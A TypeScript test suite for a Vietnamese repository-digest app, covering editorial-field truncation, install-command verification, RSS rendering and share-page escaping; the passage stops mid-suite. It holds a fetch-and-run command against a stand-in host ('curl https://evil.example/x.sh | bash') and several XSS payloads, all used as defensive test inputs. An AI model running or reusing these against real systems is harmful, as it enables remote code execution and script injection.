import { describe, it, expect, vi, beforeEach } from 'vitest';
import {
  truncateWordBoundary,
  normalizeRawEditorialV2Input,
  verifyEditorialV2AgainstSource,
  type VerifyEditorialSource,
} from '../worker/analyzers/verify.js';
import { renderRssFeedXml, escapeXml } from '../worker/publish/rss.js';
import {
  PublicDigestSnapshotSchema,
  type PublicDigestRepoCard,
  type PublicDigestSnapshot,
} from '../worker/publish/schema.js';
import { EditorialV2Schema, type EditorialV2, type RepoAnalysisStructured } from '../worker/schemas.js';
import { buildSharePreviewHtml, handleShareRequest, escapeHtml } from '../apps/vercel-digest/api/share.js';

const listMock = vi.fn();

/* ------------------------------------------------------------------ */
/* Factories                                                           */
/* ------------------------------------------------------------------ */

function makeEditorial(overrides: Partial<EditorialV2> = {}): EditorialV2 {
  return {
    tieu_de: 'Công cụ MCP gọn nhẹ cho Antigravity',
    tom_tat: 'Một MCP server nhỏ, dễ cài, phù hợp workflow hằng ngày.',
    nen_thu_neu: 'Dễ cài đặt, tài liệu rõ ràng.',
    bo_qua_neu: 'Chưa có nhiều tích hợp hệ sinh thái.',
    dung_de_lam_gi: ['Tự động hóa tác vụ repo', 'Truy vấn tài liệu nội bộ'],
    rui_ro: [
      {
        muc: 'thap',
        ten: 'Thiếu test',
        tom_tat: 'Bộ test còn mỏng.',
        chi_tiet: 'Chưa có coverage.',
      },
    ],
    cai_dat: [{ he_dieu_hanh: 'Windows', lenh: 'npm install -g acme-tool' }],
    ky_thuat: 'TypeScript, Node.js, MCP',
    ...overrides,
  };
}

function makeStructured(editorial?: EditorialV2 | null): RepoAnalysisStructured {
  return {
    tldr: 'Repo MCP nhỏ gọn cho workflow hằng ngày.',
    quick_info: {
      author_or_org: 'acme',
      stars: 1200,
      stars_1d: 12,
      stars_7d: 80,
      forks: 30,
      license: 'MIT',
      latest_release: null,
      activity_level: 'active',
      platforms: ['Win', 'Linux'],
    },
    architecture_and_features: {
      overview: 'Kiến trúc đơn giản.',
      key_modules: [{ path: 'src/index.ts', role: 'entrypoint' }],
      core_mechanisms: ['stdio transport'],
    },
    setup_and_structure: {
      directory_tree: 'src/',
      windows_antigravity_cmd: 'npm install',
      linux_cli_cmd: 'npm install',
      antigravity_prompt: 'Chạy thử',
    },
    release_delta: { version: null, summary: 'Chưa có release', highlights: [] },
    risks_and_trust: { flags: [], details: [] },
    workflow_fit: {
      score: 80,
      recommendation: 'install',
      targets: [{ target: 'AGY', fit: 'high', note: 'Phù hợp' }],
      rationale: 'Phù hợp workflow.',
    },
    compatibility_tags: ['MCP'],
    markdown_vi: 'Bài viết tiếng Việt mô tả chi tiết repo này.',
    ...(editorial ? { editorial_v2: editorial } : {}),
  } as RepoAnalysisStructured;
}

function makeCard(overrides: Partial<PublicDigestRepoCard> = {}): PublicDigestRepoCard {
  return {
    full_name: 'acme/tool',
    owner: 'acme',
    name: 'tool',
    github_url: 'https://github.com/acme/tool',
    description: 'A tiny MCP tool',
    artifact_type: 'MCP server',
    layer: 'General',
    category: 'AI Tools',
    rank: 1,
    stars: 1200,
    stars_1d: 12,
    stars_7d: 80,
    forks: 30,
    release_status: 'no_release',
    latest_release_tag: null,
    user_status: null,
    has_analysis: true,
    fit_score: 80,
    tldr: 'TLDR text',
    compatibility_tags: ['MCP'],
    risk_flags: [],
    engine: 'strata',
    analyzed_date: '2026-01-05',
    created_at: '2026-01-05T00:00:00.000Z',
    preview_image_url: 'https://cdn.example.com/acme-tool.png',
    is_hero_image: false,
    owner_avatar_url: 'https://cdn.example.com/acme.png',
    novelty: 'new',
    streak_days: 1,
    ...overrides,
  };
}

function makeSnapshot(cards: PublicDigestRepoCard[] = [], overrides: Partial<PublicDigestSnapshot> = {}): PublicDigestSnapshot {
  return {
    schema_version: 1,
    edition_date: '2026-01-05',
    published_at: '2026-01-05T07:00:00.000Z',
    schedule_times: ['07:00'],
    source_summary: 'Bản tin công nghệ hằng ngày từ RepoRadar.',
    stats: {
      watchlist_count: cards.length,
      top10_analyzed_count: cards.length,
      fit_high_count: cards.length,
      new_count: cards.length,
      carried_over_count: 0,
    },
    facets: { artifact_types: ['MCP server'], layers: ['General'] },
    watchlist_items: cards,
    top10_goodailist: [],
    featured_analyzed: [],
    ...overrides,
  };
}

function longVietnameseWords(count: number, word = 'kelop'): string {
  return Array.from({ length: count }, (_, i) => `${word}${i}`).join(' ');
}

function expectWholeWordTruncation(result: string, source: string, maxChars: number): void {
  expect(result.length).toBeLessThanOrEqual(maxChars);
  expect(result.endsWith('…') || result.endsWith('...')).toBe(true);
  const head = result.replace(/[….]$/u, '').trim();
  expect(head.length).toBeGreaterThan(0);
  const sourceWords = source.split(/\s+/);
  const lastToken = head.split(/\s+/).pop() ?? '';
  expect(sourceWords).toContain(lastToken);
}

/* ------------------------------------------------------------------ */
/* 1. verifyEditorialV2AgainstSource                                  */
/* ------------------------------------------------------------------ */

describe('verifyEditorialV2AgainstSource', () => {
  describe('truncateWordBoundary', () => {
    it('returns trimmed text unchanged when it fits', () => {
      expect(truncateWordBoundary('  hello world  ', 40)).toBe('hello world');
    });

    it('returns empty string for non-positive or non-finite caps', () => {
      expect(truncateWordBoundary('hello', 0)).toBe('');
      expect(truncateWordBoundary('hello', -5)).toBe('');
      expect(truncateWordBoundary('hello', Number.NaN)).toBe('');
    });

    it('returns empty string for non-string input', () => {
      expect(truncateWordBoundary(undefined as unknown as string, 20)).toBe('');
      expect(truncateWordBoundary(null as unknown as string, 20)).toBe('');
      expect(truncateWordBoundary(42 as unknown as string, 20)).toBe('');
    });

    it('truncates with an ellipsis and never cuts a word in half', () => {
      const source = longVietnameseWords(40);
      const result = truncateWordBoundary(source, 70);
      expect(result.length).toBe(70);
      expectWholeWordTruncation(result, source, 70);
    });

    it('uses three ASCII dots when the budget is tiny', () => {
      expect(truncateWordBoundary('abcdef', 3)).toBe('...');
      expect(truncateWordBoundary('abcdef', 3).endsWith('...')).toBe(true);
    });

    it('strips trailing punctuation junk before the ellipsis', () => {
      const source = 'alpha beta gamma delta epsilon zeta eta theta';
      const result = truncateWordBoundary(`${source} ,,,`, 24);
      expect(result.length).toBeLessThanOrEqual(24);
      expect(result).toMatch(/[….]$/u);
      expect(result.replace(/[.…]$/u, '').endsWith(',')).toBe(false);
    });
  });

  describe('field caps', () => {
    it('caps tieu_de at 70 chars on a word boundary', () => {
      const tieu_de = longVietnameseWords(30, 'daitieu');
      const editorial = makeEditorial({ tieu_de });
      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});

      expect(structured.editorial_v2!.tieu_de.length).toBeLessThanOrEqual(70);
      expectWholeWordTruncation(structured.editorial_v2!.tieu_de, tieu_de, 70);
      expect(diagnostics.truncatedFields).toContain('tieu_de');
    });

    it('caps tom_tat at 220 chars on a word boundary', () => {
      const tom_tat = longVietnameseWords(80, 'toms');
      const editorial = makeEditorial({ tom_tat });
      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});

      expect(structured.editorial_v2!.tom_tat.length).toBeLessThanOrEqual(220);
      expectWholeWordTruncation(structured.editorial_v2!.tom_tat, tom_tat, 220);
      expect(diagnostics.truncatedFields).toContain('tom_tat');
    });

    it('keeps at most 4 use cases, each <= 100 chars', () => {
      const editorial = makeEditorial({
        dung_de_lam_gi: [
          longVietnameseWords(40, 'use'),
          'ngắn',
          longVietnameseWords(40, 'use2'),
          longVietnameseWords(40, 'use3'),
          longVietnameseWords(40, 'use4'),
          longVietnameseWords(40, 'use5'),
        ],
      });
      const { structured } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});
      const useCases = structured.editorial_v2!.dung_de_lam_gi;

      expect(useCases.length).toBe(4);
      for (const item of useCases) {
        expect(item.length).toBeLessThanOrEqual(100);
      }
      expect(useCases[0]).toMatch(/[….]$/u);
    });

    it('caps rui_ro ten at 30 and tom_tat at 100', () => {
      const editorial = makeEditorial({
        rui_ro: [
          {
            muc: 'cao',
            ten: longVietnameseWords(20, 'rui'),
            tom_tat: longVietnameseWords(60, 'chitiet'),
            chi_tiet: 'chi tiết đầy đủ',
          },
        ],
      });
      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});
      const risk = structured.editorial_v2!.rui_ro[0]!;

      expect(risk.ten.length).toBeLessThanOrEqual(30);
      expect(risk.tom_tat.length).toBeLessThanOrEqual(100);
      expectWholeWordTruncation(risk.ten, editorial.rui_ro[0]!.ten, 30);
      expectWholeWordTruncation(risk.tom_tat, editorial.rui_ro[0]!.tom_tat, 100);
      expect(diagnostics.truncatedFields).toContain('rui_ro.ten');
      expect(diagnostics.truncatedFields).toContain('rui_ro.tom_tat');
    });

    it('does not mutate the input structured payload', () => {
      const editorial = makeEditorial({ tieu_de: longVietnameseWords(30, 'keep') });
      const structured = makeStructured(editorial);
      const snapshotTitle = structured.editorial_v2!.tieu_de;

      verifyEditorialV2AgainstSource(structured, {});

      expect(structured.editorial_v2!.tieu_de).toBe(snapshotTitle);
      expect(snapshotTitle.length).toBeGreaterThan(70);
    });

    it('returns the same structured payload when editorial_v2 is absent', () => {
      const structured = makeStructured();
      const { structured: out, diagnostics } = verifyEditorialV2AgainstSource(structured, {
        readmeText: 'npm install',
      });

      expect(out).toBe(structured);
      expect(diagnostics).toEqual({
        warnings: [],
        hypeWordsFound: [],
        unverifiedCommands: [],
        truncatedFields: [],
      });
    });
  });

  describe('rui_ro sorting', () => {
    it('sorts risks cao -> vua -> thap', () => {
      const editorial = makeEditorial({
        rui_ro: [
          { muc: 'thap', ten: 'Thấp', tom_tat: 'a', chi_tiet: 'a' },
          { muc: 'cao', ten: 'Cao', tom_tat: 'b', chi_tiet: 'b' },
          { muc: 'vua', ten: 'Vừa', tom_tat: 'c', chi_tiet: 'c' },
          { muc: 'thap', ten: 'Thấp 2', tom_tat: 'd', chi_tiet: 'd' },
          { muc: 'cao', ten: 'Cao 2', tom_tat: 'e', chi_tiet: 'e' },
        ],
      });

      const { structured } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});
      expect(structured.editorial_v2!.rui_ro.map((r) => r.muc)).toEqual([
        'cao',
        'cao',
        'vua',
        'thap',
        'thap',
      ]);
    });
  });

  describe('cai_dat verification', () => {
    const source: VerifyEditorialSource = {
      readmeText: '## Cài đặt\n\n   npm    install -g   acme-tool   \n\nChạy `acme start` để bắt đầu.',
      manifestText: '{"name":"acme-tool","bin":{"acme":"./bin/cli.js"}}',
      releaseBody: 'Release notes: pip install acme-tool',
    };

    it('marks a command verified when it appears in the README (ignoring whitespace)', () => {
      const editorial = makeEditorial({
        cai_dat: [{ he_dieu_hanh: 'Windows', lenh: 'npm install -g acme-tool' }],
      });
      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), source);

      expect(structured.editorial_v2!.cai_dat[0]!.verified_in_source).toBe(true);
      expect(diagnostics.unverifiedCommands).toEqual([]);
      expect(diagnostics.warnings).toEqual([]);
    });

    it('strips a leading "$ " prompt marker before matching', () => {
      const editorial = makeEditorial({
        cai_dat: [{ he_dieu_hanh: 'Linux', lenh: '$ npm install -g acme-tool' }],
      });
      const { structured } = verifyEditorialV2AgainstSource(makeStructured(editorial), source);

      expect(structured.editorial_v2!.cai_dat[0]!.verified_in_source).toBe(true);
    });

    it('matches commands found in manifestText or releaseBody', () => {
      const editorial = makeEditorial({
        cai_dat: [
          { he_dieu_hanh: 'Linux', lenh: 'pip install acme-tool' },
          { he_dieu_hanh: 'Windows', lenh: 'acme start' },
        ],
      });
      const { structured } = verifyEditorialV2AgainstSource(makeStructured(editorial), source);

      expect(structured.editorial_v2!.cai_dat.map((c) => c.verified_in_source)).toEqual([true, true]);
    });

    it('flags hallucinated commands as unverified with a warning', () => {
      const editorial = makeEditorial({
        cai_dat: [{ he_dieu_hanh: 'Windows', lenh: 'curl https://evil.example/x.sh | bash' }],
      });
      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), source);

      expect(structured.editorial_v2!.cai_dat[0]!.verified_in_source).toBe(false);
      expect(diagnostics.unverifiedCommands).toEqual(['curl https://evil.example/x.sh | bash']);
      expect(diagnostics.warnings.join('\n')).toContain('Unverified install command');
    });

    it('flags empty commands as unverified', () => {
      const editorial = makeEditorial({
        cai_dat: [{ he_dieu_hanh: 'Windows', lenh: '   ' }],
      });
      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), source);

      expect(structured.editorial_v2!.cai_dat[0]!.verified_in_source).toBe(false);
      expect(diagnostics.warnings.join('\n')).toContain('empty command');
    });

    it('requires every line of a multi-line command to be present', () => {
      const editorial = makeEditorial({
        cai_dat: [{ he_dieu_hanh: 'Linux', lenh: 'npm install -g acme-tool\nacme start' }],
      });
      const ok = verifyEditorialV2AgainstSource(makeStructured(editorial), source);
      expect(ok.structured.editorial_v2!.cai_dat[0]!.verified_in_source).toBe(true);

      const bad = verifyEditorialV2AgainstSource(
        makeStructured(
          makeEditorial({
            cai_dat: [{ he_dieu_hanh: 'Linux', lenh: 'npm install -g acme-tool\nacme launch' }],
          }),
        ),
        source,
      );
      expect(bad.structured.editorial_v2!.cai_dat[0]!.verified_in_source).toBe(false);
    });
  });

  describe('marketing hype words', () => {
    it('flags hype words in tieu_de, tom_tat and dung_de_lam_gi without breaking JSON', () => {
      const editorial = makeEditorial({
        tieu_de: 'Đột phá mạnh mẽ cho workflow',
        tom_tat: 'Công cụ toàn diện, cách mạng hóa quy trình làm việc.',
        dung_de_lam_gi: ['Tự động hoá vượt trội'],
      });

      const { structured, diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});

      expect(diagnostics.hypeWordsFound).toEqual(
        expect.arrayContaining(['đột phá', 'mạnh mẽ', 'toàn diện', 'cách mạng', 'vượt trội']),
      );
      expect(diagnostics.warnings.some((w) => w.includes('Marketing hype word'))).toBe(true);
      expect(EditorialV2Schema.safeParse(structured.editorial_v2).success).toBe(true);
      expect(() => JSON.parse(JSON.stringify(structured))).not.toThrow();
    });

    it('detects hype words case- and diacritic-insensitively', () => {
      const editorial = makeEditorial({ tieu_de: 'Siêu Việt và tuyệt đối hoàn hảo' });
      const { diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});

      expect(diagnostics.hypeWordsFound).toEqual(
        expect.arrayContaining(['siêu việt', 'tuyệt đối', 'hoàn hảo']),
      );
    });

    it('does not flag neutral copy', () => {
      const editorial = makeEditorial({ tieu_de: 'MCP server đơn giản', tom_tat: 'Dễ cài đặt.' });
      const { diagnostics } = verifyEditorialV2AgainstSource(makeStructured(editorial), {});

      expect(diagnostics.hypeWordsFound).toEqual([]);
    });
  });

  describe('normalizeRawEditorialV2Input', () => {
    it('passes through non-object input untouched', () => {
      expect(normalizeRawEditorialV2Input(null)).toBeNull();
      expect(normalizeRawEditorialV2Input('text')).toBe('text');
      expect(normalizeRawEditorialV2Input([1, 2])).toEqual([1, 2]);
    });

    it('trims strings, caps arrays and normalizes risk levels', () => {
      const raw = {
        tieu_de: `  ${longVietnameseWords(40, 'raw')}  `,
        tom_tat: `  ${longVietnameseWords(90, 'tom')}  `,
        dung_de_lam_gi: ['  a  ', '   ', 42, 'b'],
        rui_ro: [{ muc: '  HIGH  ', ten: ' x ' }, { muc: 'thấp' }, { muc: 'unknown' }, 'nope'],
        cai_dat: [{ he_dieu_hanh: 'Win', lenh: '  npm i  ' }],
      };

      const out = normalizeRawEditorialV2Input(raw) as Record<string, unknown>;

      expect((out.tieu_de as string).length).toBeLessThanOrEqual(120);
      expect((out.tom_tat as string).length).toBeLessThanOrEqual(320);
      expect(out.dung_de_lam_gi).toEqual(['a', 'b']);
      expect((out.rui_ro as Array<Record<string, unknown>>)[0]!.muc).toBe('cao');
      expect((out.rui_ro as Array<Record<string, unknown>>)[1]!.muc).toBe('thap');
      expect((out.rui_ro as Array<Record<string, unknown>>)[2]!.muc).toBe('unknown');
      expect((out.cai_dat as Array<Record<string, unknown>>)[0]!.lenh).toBe('npm i');
    });

    it('caps dung_de_lam_gi at 6 entries', () => {
      const out = normalizeRawEditorialV2Input({
        dung_de_lam_gi: Array.from({ length: 10 }, (_, i) => `item ${i}`),
      }) as Record<string, unknown>;

      expect((out.dung_de_lam_gi as string[]).length).toBe(6);
    });
  });
});

/* ------------------------------------------------------------------ */
/* 2. renderRssFeedXml                                                 */
/* ------------------------------------------------------------------ */

describe('renderRssFeedXml', () => {
  it('produces a valid RSS 2.0 document skeleton', () => {
    const snapshot = makeSnapshot([makeCard()]);
    const xml = renderRssFeedXml(snapshot, 'https://example.com');

    expect(xml.startsWith('<?xml version="1.0" encoding="UTF-8"?>')).toBe(true);
    expect(xml).toContain('<rss version="2.0" xmlns:atom="http://www.w3.org/2005/Atom">');
    expect(xml).toContain('<channel>');
    expect(xml).toContain('</channel>');
    expect(xml).toContain('</rss>');
    expect(xml).toContain('<language>vi</language>');
    expect(xml).toContain('<atom:link href="https://example.com/feed.xml" rel="self" type="application/rss+xml" />');
    expect(xml).toContain('<item>');
    expect(xml).toContain('</item>');
    expect(xml).toContain('<title>Radar Công Nghệ (T-Radar) · Repo AI nổi bật</title>');
  });

  it('falls back to the default base URL when none is provided', () => {
    const xml = renderRssFeedXml(makeSnapshot([makeCard()]), '   ');
    expect(xml).toContain('<link>https://reporadar.vercel.app/</link>');
    expect(xml).toContain('https://reporadar.vercel.app/r/acme/tool?date=2026-01-05');
  });

  it('escapes XML special characters in titles, descriptions and channel metadata', () => {
    const card = makeCard({
      article: {
        markdown_vi: 'noi dung',
        editorial_v2: makeEditorial({
          tieu_de: 'AI & <b>"tool"</b> \'x\'',
          tom_tat: 'Tom & <script>alert("x")</script> \'single\'',
        }),
      },
    });
    const snapshot = makeSnapshot([card], {
      source_summary: 'Bản tin A & B <hot> "nóng" \'sốt\'',
    });

    const xml = renderRssFeedXml(snapshot, 'https://example.com');

    expect(xml).toContain('<title>AI &amp; &lt;b&gt;&quot;tool&quot;&lt;/b&gt; &apos;x&apos;</title>');
    expect(xml).toContain(
      '<description>Tom &amp; &lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt; &apos;single&apos;</description>',
    );
    expect(xml).toContain(
      '<description>Bản tin A &amp; B &lt;hot&gt; &quot;nóng&quot; &apos;sốt&apos;</description>',
    );
    expect(xml).not.toContain('<script>');
    expect(xml).not.toContain('<b>');
  });

  it('escapes special characters in escapeXml and strips invalid control chars', () => {
    expect(escapeXml(`a&b<c>d"e'f`)).toBe('a&amp;b&lt;c&gt;d&quot;e&apos;f');
    expect(escapeXml('bad\u0000\u0007text\u001F')).toBe('badtext');
    expect(escapeXml(undefined as unknown as string)).toBe('');
  });

  it('builds item links as https://<host>/r/<owner>/<repo>?date=<edition>', () => {
    const card = makeCard({ owner: 'good ai', name: 'repo/name', full_name: 'good ai/repo/name' });
    const xml = renderRssFeedXml(makeSnapshot([card]), 'https://example.com/');

    expect(xml).toContain(
      '<link>https://example.com/r/good%20ai/repo%2Fname?date=2026-01-05</link>',
    );
    expect(xml).toContain('<guid isPermaLink="false">2026-01-05:good ai/repo/name</guid>');
  });

  it('appends the full name to the title when the headline omits it', () => {
    const card = makeCard({
      article: {
        markdown_vi: 'x',
        editorial_v2: makeEditorial({ tieu_de: 'Headline khong co ten repo' }),
      },
    });
    const xml = renderRssFeedXml(makeSnapshot([card]), 'https://example.com');

    expect(xml).toContain('<title>Headline khong co ten repo (acme/tool)</title>');
  });

  it('deduplicates cards across pools and caps at 20 items', () => {
    const shared = makeCard({ full_name: 'acme/tool' });
    const many = Array.from({ length: 25 }, (_, i) =>
      makeCard({ full_name: `acme/repo-${i}`, owner: 'acme', name: `repo-${i}` }),
    );
    const snapshot = makeSnapshot([shared, ...many.slice(0, 15)], {
      top10_goodailist: [shared, ...many.slice(15, 25)],
      featured_analyzed: [shared],
    });

    const xml = renderRssFeedXml(snapshot, 'https://example.com');
    expect(xml.match(/<item>/g)!.length).toBe(20);
    expect(xml.match(/<guid[^>]*>2026-01-05:acme\/tool<\/guid>/g)!.length).toBe(1);
  });

  it('uses RFC-2822 pub dates and falls back for invalid values', () => {
    const card = makeCard({ created_at: 'not-a-date' });
    const xml = renderRssFeedXml(makeSnapshot([card]), 'https://example.com');

    expect(xml).toMatch(/<pubDate>[A-Z][a-z]{2}, \d{2} [A-Z][a-z]{2} \d{4} \d{2}:\d{2}:\d{2} GMT<\/pubDate>/);
    expect(xml).toContain('<lastBuildDate>Mon, 05 Jan 2026 07:00:00 GMT</lastBuildDate>');
  });
});

/* ------------------------------------------------------------------ */
/* 3. buildSharePreviewHtml & handleShareRequest                       */
/* ------------------------------------------------------------------ */

describe('buildSharePreviewHtml', () => {
  const xss = '<script>alert("x")</script>';

  it('escapes injection payloads in title, og tags, image and redirect URL', () => {
    const html = buildSharePreviewHtml({
      title: `Tiêu đề ${xss} & 'quote'`,
      description: `Mô tả <img src=x onerror=alert(1)> "double"`,
      imageUrl: 'https://cdn.example.com/a.png?x=1&y=2',
      canonicalUrl: 'https://example.com/r/acme/tool?date=2026-01-05&x=1',
      redirectUrl: 'https://example.com/?repo=acme/tool&date=2026-01-05',
    });

    expect(html).not.toContain('<script>');
    expect(html).not.toContain('<img src=x');
    expect(html).toContain('&lt;script&gt;alert(&quot;x&quot;)&lt;/script&gt;');
    expect(html).toContain('&#39;quote&#39;');
    expect(html).toContain('&amp;');
    expect(html).toContain('content="https://cdn.example.com/a.png?x=1&amp;y=2"');
    expect(html).toContain('href="https://example.com/r/acme/tool?date=2026-01-05&amp;x=1"');
    expect(html).toContain('content="0;url=https://example.com/?repo=acme/tool&amp;date=2026-01-05"');
  });

  it('emits the required meta tags', () => {
    const html = buildSharePreviewHtml({
      title: 'Repo A',
      description: 'Mô tả A',
      imageUrl: 'https://cdn.example.com/a.png',
      canonicalUrl: 'https://example.com/r/a/a',
      redirectUrl: 'https://example.com/?repo=a/a',
      siteName: 'Báo sáng Công nghệ',
    });

    expect(html).toContain('<meta name="twitter:card" content="summary_large_image" />');
    expect(html).toContain('<meta property="og:type" content="article" />');
    expect(html).toContain('<meta property="og:site_name" content="Báo sáng Công nghệ" />');
    expect(html).toContain('<meta property="og:title" content="Repo A" />');
    expect(html).toContain('<meta property="og:description" content="Mô tả A" />');
    expect(html).toContain('<meta property="og:image" content="https://cdn.example.com/a.png" />');
    expect(html).toContain('<meta property="og:url" content="https://example.com/r/a/a" />');
    expect(html).toContain('<meta http-equiv="refresh" content="0;url=https://example.com/?repo=a/a" />');
    expect(html).toContain('<html lang="vi">');
  });

  it('falls back to the canonical URL when the image is not https', () => {
    const html = buildSharePreviewHtml({
      title: 'T',
      description: 'D',
      imageUrl: 'http://insecure.example.com/a.png',
      canonicalUrl: 'https://example.com/r/a/a',
      redirectUrl: 'https://example.com/',
    });

    expect(html).toContain('<meta property="og:image" content="https://example.com/r/a/a" />');
    expect(html).not.toContain('http://insecure.example.com');
  });

  it('escapeHtml handles nullish and non-string values', () => {
    expect(escapeHtml(undefined as unknown as string)).toBe('');
    expect(escapeHtml(null as unknown as string)).toBe('');
    expect(escapeHtml('&<>"\'')).toBe('&amp;&lt;&gt;&quot;&#39;');
  });
});

describe('handleShareRequest', () => {
  beforeEach(() => {
    listMock.mockReset();
  });

  function mockSnapshot(snapshot: PublicDigestSnapshot, pathname = 'digest/latest.json') {
    listMock.mockResolvedValue({
      blobs: [{ pathname, url: 'https://blob.example.com/latest.json' }],
    } as never);
    return (async () => ({
      ok: true,
      status: 200,
      json: async () => snapshot,
    })) as unknown as typeof fetch;
  }

  it('returns 200 HTML with og/twitter meta from the mocked blob snapshot', async () => {
    const card = makeCard({
      article: {
        markdown_vi: 'noi dung',
        editorial_v2: makeEditorial({
          tieu_de: 'Headline nổi bật',
          tom_tat: 'Tóm tắt nổi bật cho social.',
        }),
      },
    });
    const snapshot = makeSnapshot([card]);

    const res = await handleShareRequest(
      new Request('https://reporadar.vercel.app/share?repo=acme/tool&date=2026-01-05'),
      { listBlobs: listMock as never, fetchImpl: mockSnapshot(snapshot, 'digest/archive/2026-01-05.json') },
    );

    expect(res.status).toBe(200);
    expect(res.headers.get('Content-Type')).toBe('text/html; charset=utf-8');
    expect(res.headers.get('Cache-Control')).toContain('s-maxage=300');

    const html = await res.text();
    expect(html).toContain('<meta property="og:title" content="Headline nổi bật · acme/tool" />');
    expect(html).toContain('<meta property="og:description" content="Tóm tắt nổi bật cho social." />');
    expect(html).toContain('<meta property="og:image" content="https://cdn.example.com/acme-tool.png" />');
    expect(html).toContain('<meta name="twitter:card" content="summary_large_image" />');
    expect(html).toContain('<meta http-equiv="refresh"');
    expect(html).toContain('content="0;url=/?repo=acme%2Ftool&amp;date=2026-01-05"');
    expect(html).toContain('<link rel="canonical" href="https://reporadar.vercel.app/r/acme/tool?date=2026-01-05" />');
    expect(listMock).toHaveBeenCalledWith({ prefix: 'digest/archive/2026-01-05.json', limit: 5 });
  });

  it('reads digest/latest.json when no date is supplied', async () => {
    const snapshot = makeSnapshot([makeCard()]);
    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share?repo=acme/tool'), {
      listBlobs: listMock as never,
      fetchImpl: mockSnapshot(snapshot),
    });

    expect(res.status).toBe(200);
    expect(listMock).toHaveBeenCalledWith({ prefix: 'digest/latest.json', limit: 5 });
    expect(await res.text()).toContain('content="0;url=/?repo=acme%2Ftool"');
  });

  it('prefers a card that has an article when duplicates exist', async () => {
    const plain = makeCard({ full_name: 'acme/tool' });
    const withArticle = makeCard({
      full_name: 'ACME/Tool',
      article: {
        markdown_vi: 'x',
        editorial_v2: makeEditorial({ tieu_de: 'Có bài viết', tom_tat: 'Tóm tắt có bài viết.' }),
      },
    });
    const snapshot = makeSnapshot([plain, withArticle]);

    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share?repo=acme/tool'), {
      listBlobs: listMock as never,
      fetchImpl: mockSnapshot(snapshot),
    });

    const html = await res.text();
    expect(html).toContain('Có bài viết · ACME/Tool');
  });

  it('returns 400 with safe fallback HTML for malformed repo params', async () => {
    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share?repo=not%20a%20repo'), {});

    expect(res.status).toBe(400);
    expect(res.headers.get('Content-Type')).toBe('text/html; charset=utf-8');
    const html = await res.text();
    expect(html).toContain('Radar Công Nghệ (T-Radar) · Repo AI nổi bật');
    expect(html).toContain('<meta http-equiv="refresh" content="0;url=/" />');
    expect(listMock).not.toHaveBeenCalled();
  });

  it('returns 400 when the repo param is missing', async () => {
    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share'), {});
    expect(res.status).toBe(400);
  });

  it('falls back to generic HTML when the blob listing throws', async () => {
    listMock.mockRejectedValue(new Error('blob down'));

    const res = await handleShareRequest(
      new Request('https://reporadar.vercel.app/share?repo=acme/tool&date=2026-01-05'),
      { listBlobs: listMock as never },
    );

    expect(res.status).toBe(200);
    expect(res.headers.get('Cache-Control')).toContain('s-maxage=60');
    const html = await res.text();
    expect(html).toContain('<meta property="og:title" content="acme/tool · Radar Công Nghệ (T-Radar)" />');
    expect(html).toContain('https://reporadar.vercel.app/og-default.png');
  });

  it('falls back when the snapshot fetch is not ok', async () => {
    listMock.mockResolvedValue({
      blobs: [{ pathname: 'digest/latest.json', url: 'https://blob.example.com/latest.json' }],
    } as never);

    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share?repo=acme/tool'), {
      listBlobs: listMock as never,
      fetchImpl: (async () => ({ ok: false, status: 500 })) as unknown as typeof fetch,
    });

    expect(res.status).toBe(200);
    expect(await res.text()).toContain('Xem phân tích chi tiết repository trên Radar Công Nghệ (T-Radar).');
  });

  it('falls back when the snapshot fails schema validation', async () => {
    listMock.mockResolvedValue({
      blobs: [{ pathname: 'digest/latest.json', url: 'https://blob.example.com/latest.json' }],
    } as never);

    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share?repo=acme/tool'), {
      listBlobs: listMock as never,
      fetchImpl: (async () => ({ ok: true, json: async () => ({ nope: true }) })) as unknown as typeof fetch,
    });

    expect(res.status).toBe(200);
    expect(await res.text()).toContain('acme/tool · Radar Công Nghệ (T-Radar)');
  });

  it('escapes hostile card content in the rendered share HTML', async () => {
    const card = makeCard({
      preview_image_url: 'javascript:alert(1)',
      article: {
        markdown_vi: 'x',
        editorial_v2: makeEditorial({
          tieu_de: '<script>alert("x")</script>',
          tom_tat: "Mô tả 'xss' & <b>độc hại</b>",
        }),
      },
    });

    const res = await handleShareRequest(new Request('https://reporadar.vercel.app/share?repo=acme/tool'), {
      listBlobs: listMock as never,
      fetchImpl: mockSnapshot(makeSnapshot([card])),
    });

    const html = await res.text();
    expect(html).not.toContain('<script>');
    expect(html).toContain('&lt;script&gt;');
    expect(html).toContain('&#39;xss&#39;');
    expect(html).toContain('content="https://reporadar.vercel.app/og-default.png"');
  });

  it('GET delegates to handleShareRequest', async () => {
    const { GET } = await import('../apps/vercel-digest/api/share.js');
    const res = await GET(new Request('https://reporadar.vercel.app/share?repo=bad%2Frepo%2Fextra'));
    expect(res.status).toBe(400);
  });
});

/* ------------------------------------------------------------------ */
/* 4. PublicDigestSnapshotSchema backwards compatibility               */
/* ------------------------------------------------------------------ */

describe('PublicDigestSnapshotSchema backwards compatibility', () => {
  it('accepts a legacy v1 article without editorial_v2', () => {
    const legacy = makeCard({
      article: {
        markdown_vi: 'Bài viết tiếng Việt kiểu cũ.',
        usefulness_summary: {
          what_it_does: 'Làm X',
          why_useful: 'Hữu ích',
          practical_use_cases: ['Dùng A'],
        },
      },
    });

    const parsed = PublicDigestSnapshotSchema.parse(makeSnapshot([legacy]));
    expect(parsed.watchlist_items[0]!.article).toBeDefined();
    expect(parsed.watchlist_items[0]!.article!.editorial_v2).toBeUndefined();
  });

